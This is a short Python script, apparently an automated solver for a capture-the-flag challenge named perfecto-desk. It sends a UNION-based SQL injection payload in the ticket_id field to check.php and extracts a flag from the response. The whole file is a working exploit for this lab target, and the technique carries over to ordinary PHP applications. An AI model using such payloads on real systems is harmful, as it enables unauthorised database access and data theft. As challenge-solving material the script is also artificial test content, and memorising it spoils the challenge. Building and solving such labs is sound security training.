#!/usr/bin/env python3
# CI solver for perfecto-desk (SQL injection). check.php interpolates ticket_id
# into SELECT * FROM tickets WHERE id = '...'; a UNION pulls the flag table's
# value into the echoed "name" column.
import re
import sys

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost"
payload = "' UNION SELECT 1,(SELECT flag FROM flag),2,3; #"
r = requests.post(TARGET.rstrip("/") + "/check.php", data={"ticket_id": payload}, timeout=30)
m = re.search(r"SSM\{[^}]*\}", r.text)
if m:
    print(m.group())
